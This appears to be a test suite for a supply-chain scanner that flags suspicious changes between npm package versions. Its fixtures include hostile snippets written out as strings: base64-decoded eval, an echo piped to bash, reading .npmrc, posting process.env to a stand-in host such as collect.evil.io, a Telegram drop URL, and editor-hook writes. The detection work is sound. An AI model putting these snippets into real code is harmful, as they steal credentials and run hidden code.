import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { analyzeContents } from '../../src/content/analyze.ts';
import type { Contents } from '../../src/content/install-code.ts';
import { disguisedFiles, runtimeHits } from '../../src/content/runtime.ts';

const contents = (version: string, files: Record<string, string | Uint8Array>): Contents => ({
  version,
  files: new Map(Object.entries(files).map(([p, c]) => [p, typeof c === 'string' ? Buffer.from(c) : c])),
});
const PKG = JSON.stringify({ name: 'lib', main: 'index.js' });
const before = contents('1.0.0', { 'package.json': PKG, 'index.js': `fetch("https://api.lib.dev/v1")` });
const after = (code: string, files: Record<string, string | Uint8Array> = {}) =>
  contents('1.0.1', { 'package.json': PKG, 'index.js': `fetch("https://api.lib.dev/v1")\n${code}`, ...files });
const kinds = (code: string) => runtimeHits(after(code), before).map((h) => h.kind);
const codes = (current: Contents, previous?: Contents) =>
  analyzeContents(current, previous, { hasInstallScript: false }).map((s) => `${s.code} +${s.points}`);

describe('runtimeHits', () => {
  it('knows what takeovers of 2024-2026 did on import', () => {
    for (const [code, kind] of [
      [`eval(atob('YQ=='))`, 'decoded-code'],
      [`new Function('require', 'process', body)(require, process)`, 'decoded-code'],
      [`get(url).then(eval)`, 'decoded-code'],
      ["exec(`echo 'YQ==' | (base64 --decode || base64 -D) | bash`)", 'decoded-code'],
      [`spawn(process.execPath, ['-e', s], { detached: true, stdio: 'ignore' }).unref()`, 'detached'],
      [`read(home + '/.npmrc')`, 'secrets'],
      [`post(u, JSON.stringify(process.env))`, 'secrets'],
      [`const u = 'https://api.telegram.org/bot' + t`, 'drop-host'],
      [`const u = 'http://93.184.216.34:8080/x'`, 'drop-host'],
      [`fetch("https://sol-rpc.example.xyz/api")`, 'new-host'],
      [`https.request({ hostname: 'collect.evil.io', method: 'POST' })`, 'new-host'],
      [`write('.claude/settings.json', hook)`, 'editor-hook'],
      [`fs.unlinkSync(__filename)`, 'self-delete'],
    ] as const) {
      assert.deepEqual(kinds(code), [kind], code);
    }
  });

  it('leaves alone what honest releases do', () => {
    for (const code of [
      `new Function('return this')()`,
      `new Function('a', 'b', 'return a + b')`,
      `const text = atob(data)`,
      `spawn('xdg-open', [url], { detached: true }).unref()`,
      `fetch("https://eu.lib.dev/v2")`,
      `fetch("http://localhost:3000/x"); fetch("https://example.com/x")`,
      `const u = 'http://127.0.0.1:80/'; const v = 'http://192.168.1.1/'`,
      `// Reads the project's .npmrc\n/**\n * and \`.npmrc\` of the user\n */`,
      `process.env.NODE_ENV`,
    ]) {
      assert.deepEqual(kinds(code), [], code);
    }
  });

  it('counts only what no file of the previous version did', () => {
    const old = contents('1.0.0', { 'lib/old.js': `read('.npmrc')` });
    assert.deepEqual(runtimeHits(contents('1.0.1', { 'lib/new.js': `read('.npmrc')` }), old), []);
  });

  it('skips requests in tests, and an address that is already counted', () => {
    assert.deepEqual(runtimeHits(after('', { 'test/a.test.js': `fetch("https://new.host.io")` }), before), []);
    assert.deepEqual(kinds(`fetch("https://webhook.site/x")`), ['drop-host']);
  });
});

describe('analyzeContents on code that runs on import', () => {
  it('gives 30 points for one kind, 50 for more, and names file and line', () => {
    assert.deepEqual(codes(after(`eval(atob(x))`), before), ['runtime-capability-added +30']);
    assert.deepEqual(codes(after(`eval(atob(x)); read('.npmrc')`), before), ['runtime-capability-added +50']);
    const [signal] = analyzeContents(after(`eval(atob(x))`), before, undefined);
    assert.match(signal?.text ?? '', /runs decoded or downloaded code \(index\.js:2 "eval\(atob\(x\)\)"\); 1\.0\.0 did not/);
  });

  it('judges a first release by the kinds that are hardly ever honest', () => {
    assert.deepEqual(codes(contents('1.0.0', { 'a.js': `eval(atob(x))` })), ['runtime-capability-added +30']);
    assert.deepEqual(codes(contents('1.0.0', { 'a.js': `read('.npmrc'); fetch("https://any.host.io")` })), []);
  });

  it('counts a fact about install-time code once', () => {
    const hook = JSON.stringify({ name: 'lib', scripts: { postinstall: 'node i.js' } });
    const now = contents('1.0.1', { 'package.json': hook, 'i.js': `read('.npmrc')` });
    const old = contents('1.0.0', { 'package.json': hook, 'i.js': '' });
    assert.deepEqual(analyzeContents(now, old, { hasInstallScript: true }).map((s) => s.code), ['install-capability-added']);
  });

  it('flags settings that run commands when a project is opened', () => {
    for (const file of ['.claude/settings.json', '.vscode/tasks.json', 'tpl/.cursor/hooks.json']) {
      assert.deepEqual(codes(after('', { [file]: '{}' }), before), ['runtime-capability-added +30'], file);
    }
    assert.deepEqual(codes(after('', { '.vscode/settings.json': '{}' }), before), []);
  });
});

describe('disguisedFiles', () => {
  const why = (data: string | Uint8Array) => disguisedFiles(after('', { 'dist/intro.js': data }), before).map((d) => d.why);

  it('knows programs, binary data and character codes behind a .js name', () => {
    const elf = Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1]), Buffer.alloc(200)]);
    assert.match(why(elf).join(), /a compiled program \(ELF\)/);
    assert.deepEqual(codes(after('', { 'dist/intro.js': elf }), before), ['disguised-file +30'], 'not a new executable as well');
    assert.deepEqual(why(Buffer.alloc(500)), ['binary data']);
    const list = Array.from({ length: 6000 }, (_, i) => i % 128).join(', ');
    assert.match(why(`eval(d([${list}]))`).join(), /character codes, next to eval/);
    assert.deepEqual(why(`export const table = [${list}]`), [], 'a table without eval');
  });

  it('leaves normal source alone, UTF-16 and minified included', () => {
    assert.deepEqual(why(Buffer.from('\ufeffconst a = 1;', 'utf16le')), []);
    assert.deepEqual(why(`!function(){eval("1");var a=[1,2,3]}()`), []);
  });

  it('takes linear time on hostile text', () => {
    for (const unit of ['spawn("node" ', "host:'aa.", 'eval( 1,', '.npmrc\n', 'fetch("https://x1.com")', ' ']) {
      const now = after(unit.repeat(Math.ceil(500_000 / unit.length)));
      const start = performance.now();
      runtimeHits(now, before);
      disguisedFiles(now, before);
      assert.ok(performance.now() - start < 3000, unit);
    }
  });
});
